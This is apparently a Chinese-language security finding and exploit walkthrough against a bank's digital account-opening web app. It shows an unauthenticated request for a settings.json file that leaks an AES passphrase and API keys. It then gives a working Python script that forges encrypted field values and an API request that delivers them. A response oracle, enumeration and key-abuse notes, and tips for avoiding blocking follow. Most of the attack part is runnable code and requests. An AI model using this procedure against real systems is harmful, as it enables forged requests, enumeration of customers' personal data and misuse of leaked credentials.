# 数字开户 onboarding settings.json 未授权泄露 AES 信封口令 leds

实测目标：`https://<TARGET_HOST>/onboarding/`（`<TARGET_HOST>` 为该数字开户 SPA 的域名）

## 1. 原始请求（匿名，无 Cookie / Authorization）

```http
GET /onboarding/assets/environment-specific-settings/settings.json HTTP/1.1
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0
Accept: */*
```

## 2. 实测响应

```http
HTTP/1.1 200
Content-Type: application/json
```

```json
{
  "backendUrl": "/onboarding/api/",
  "leds": "<REDACTED>",
  "facePhidKey": "<REDACTED>",
  "apiKey": "<REDACTED>",
  "projectId": "<REDACTED>",
  "...": "另有 appId、Google Maps key 等前端运行时配置"
}
```

要点：

- `leds` 是该 onboarding API 对敏感字段做 AES 加密所用的**口令**（不是最终密钥，见下）；
- 同文件还给出 FacePhi 生物识别 `facePhidKey`、Firebase `apiKey/projectId/appId`、Google Maps key；
- 响应约 1.2KB，纯静态文件，任何匿名访客可读。

## 3. 前端算法（从构建产物确认）

在前端 chunk（文件名带 hash，需从首页/主 bundle 反查）中可读到：

```js
this.pass = settings.leds;
// getKeyFromPassphrase = SHA-256(pass)
// 字段值格式：IV(16 字节) 的 hex（32 字符） + base64(AES-CBC-PKCS7 密文)
```

即：

```
key    = SHA-256(leds)            // 32 字节，按 AES-256 使用
iv     = 随机 16 字节
value  = iv.hex() + base64( AES-256-CBC-PKCS7(key, 明文) )
```

服务端对 `numero_documento` / `id_persona` / `telefono` / `email` / `token` 等敏感字段按此格式解密，
**没有任何“只有前端知道”的秘密**。

## 4. 离线构造信封

```python
import hashlib, os, base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

def envelope(plain: str, passphrase: str) -> str:
    key = hashlib.sha256(passphrase.encode()).digest()   # AES-256 key
    iv  = os.urandom(16)
    p = padding.PKCS7(128).padder()
    data = p.update(plain.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = e.update(data) + e.finalize()
    return iv.hex() + base64.b64encode(ct).decode()

if __name__ == "__main__":
    print(envelope("28284027", "<settings.json 里的 leds>"))
```

输出形如：

```
bac03717c2026e68e654df1c5c2954ce...
```

（32 字符 IV 十六进制 + base64 密文，可直接作为字段值）

## 5. 投递并验证

```http
POST /onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999 HTTP/1.1
Host: <TARGET_HOST>
session-id: <随机 UUIDv4>
Content-Type: application/json

{"numero_documento":"<第 4 步生成的信封>"}
```

### 判据（真假密钥分叉）

| 使用密钥 | 响应 |
|---|---|
| `SHA-256(leds)`（正确） | HTTP 500 `{"estado":"Internal Server Error","codigo":500,"tipo":"TECNICO","detalle":"10001","errores":[{"detalle":"Error al obtener el primer email","origen":"TechnicalApiException"}]}` |
| `SHA-256("deadbeef")`（对照） | HTTP 500 `javax.crypto.BadPaddingException : Given final block not properly padded. Such issues can arise if a bad key is used during decryption.` |

解读：

- 正确密钥下服务端**成功解密并进入业务逻辑**（只是在后续查库时因数据不存在抛业务错误）；
- 错误密钥下服务端抛填充异常，反证它确实用该 key 做 AES-CBC 解密且无完整性校验（无 HMAC/GCM）；
- 因此“传输层加密 + 防篡改”实际不成立：匿名者可构造任意“合法”加密字段。

## 6. 影响与延伸

- 字段级 oracle：替换 `numero_documento`/`id_persona`/`telefono`/`email` 等观察响应差异，可用于枚举与存在性判断；
- 离线解密：同口令可解前端本地存储与抓包得到的密文；
- 密钥清单外溢：`facePhidKey`（生物识别 SDK）、Firebase `apiKey/projectId/appId` 可用于对应云项目与 SDK 链路的后续枚举（可写性需另行验证，不能直接假定）。

## 7. 失败排查

- 404 或返回 HTML：SPA base href 前缀不全，或命中路由兜底；看 Content-Type 与 body 首字符。
- `BadPaddingException`：IV 不是 32 位 hex、未用 PKCS7、或密钥取错键（应是 `leds`，且做 SHA-256 而非 hex 解码）。
- 500 但非业务错误：`session-id` 缺失/格式错误、`canal`/`deal` 与前端不一致。
- 服务端 502/被拦：降频单发，不要并发。